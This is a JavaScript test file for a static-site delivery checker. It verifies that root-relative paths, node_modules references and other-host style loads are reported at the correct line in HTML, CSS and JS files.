it("delivery reads an apostrophe in a type containing json and keeps the following finding", () => {
	const unknown = '<script type="text/x-json-notes">A reader\'s note</script>';
	const late = '<script>fetch("/late.js")</script>';
	const result = checkDelivered(
		{
			site: "cloudballoon",
			pages: [],
			assets: [
				{ path: "index.html", kind: "html", text: `${unknown}\n${late}` },
			],
		},
		PART_DELIVERY,
	);

	assert.deepEqual(result, {
		findings: [
			"cloudballoon: index.html:2: root path /late.js; use a relative address",
		],
		counts: { "delivery files": 1 },
	});
});

it("delivery decodes declared JSON and other types containing json", () => {
	for (const sourceAttribute of ["", ' src="linked.js"'])
		for (const [type, decoded] of [
			["application/json", true],
			["application/ld+json", true],
			["application/ld+json; charset=utf-8", true],
			["application/json ; charset=utf-8", true],
			["text/x-json-notes", true],
			["text/x-JSON-notes", true],
			["text/example", false],
		]) {
			const text =
				'<script type="' +
				type +
				'"' +
				sourceAttribute +
				'>{"part":"node\\u005fmodules"}</script>';
			const result = checkDelivered(
				{
					site: "site",
					pages: [],
					assets: [{ path: "index.html", kind: "html", text }],
				},
				PART_DELIVERY,
			);
			assert.deepEqual(
				result.findings,
				decoded
					? [
							"site: index.html:1: names node_modules; keep packages out of delivered files",
						]
					: [],
				type,
			);
		}
});

describe("laws judge: addresses that a plain split misreads", () => {
	const checkDeliveredText = (kind, text) =>
		checkDelivered(
			{
				site: "cloudforest",
				pages: [],
				assets: [{ path: `built.${kind}`, kind, text }],
			},
			PART_DELIVERY,
		).findings;

	it("reads a data address that holds commas as one candidate of a source set", () => {
		assert.deepEqual(
			checkDeliveredText(
				"html",
				'<img srcset="data:text/plain,a,/b 1x, c.png 2x" alt="">',
			),
			[],
		);
		assert.deepEqual(
			checkDeliveredText("html", '<img srcset="data:text/plain,a, /b 1x">'),
			["cloudforest: built.html:1: root path /b; use a relative address"],
		);
	});

	it("reports another host in a style at the line of its address, not of its url( opening", () => {
		assert.deepEqual(
			readFindings(
				"",
				"<style>.a {\n background: url(\n  https://cdn.test/b.png) }</style>",
			),
			["p.html:3: a style loads https://cdn.test/b.png from another host"],
		);
		assert.deepEqual(
			readFindings("", "", [
				{
					path: "a.css",
					kind: "css",
					text: ".a {\n background: url(\n  https://cdn.test/b.png) }",
				},
			]),
			["a.css:3: loads https://cdn.test/b.png from another host"],
		);
	});

	it("names the line of the address in a style value continued across lines, in markup and in a stylesheet", () => {
		assert.deepEqual(
			checkDeliveredText(
				"html",
				'<div\n style="background:\n  url(/x.png)">x</div>',
			),
			["cloudforest: built.html:3: root path /x.png; use a relative address"],
		);
		assert.deepEqual(
			checkDeliveredText(
				"html",
				'<div\n style="background: url(/x.png);\n color: red">x</div>',
			),
			["cloudforest: built.html:2: root path /x.png; use a relative address"],
		);
		assert.deepEqual(
			checkDeliveredText(
				"css",
				".a {\n color: red;\n background: url(/x.png) }",
			),
			["cloudforest: built.css:3: root path /x.png; use a relative address"],
		);
		assert.deepEqual(
			readFindings(
				"",
				"<style>.a {\n background: url(https://cdn.test/b.png) }</style>",
			),
			["p.html:2: a style loads https://cdn.test/b.png from another host"],
		);
	});

	it("reads markup inside a script string as markup and finds a root path in its attribute", () => {
		assert.deepEqual(
			checkDeliveredText("js", "node.innerHTML = '<img src=\"/a.png\">';"),
			["cloudforest: built.js:1: root path /a.png; use a relative address"],
		);
		assert.deepEqual(
			checkDeliveredText("js", '\nconst row = `<a href="/b">b</a>`;'),
			["cloudforest: built.js:2: root path /b; use a relative address"],
		);
		assert.deepEqual(
			checkDeliveredText(
				"html",
				"<script>\nnode.innerHTML = '<form action=\"/c\"></form>';\n</script>",
			),
			["cloudforest: built.html:2: root path /c; use a relative address"],
		);
		assert.deepEqual(
			checkDeliveredText(
				"js",
				"node.innerHTML = '<img src=\"a.png\">'; const order = 'a < b';",
			),
			[],
		);
	});
});
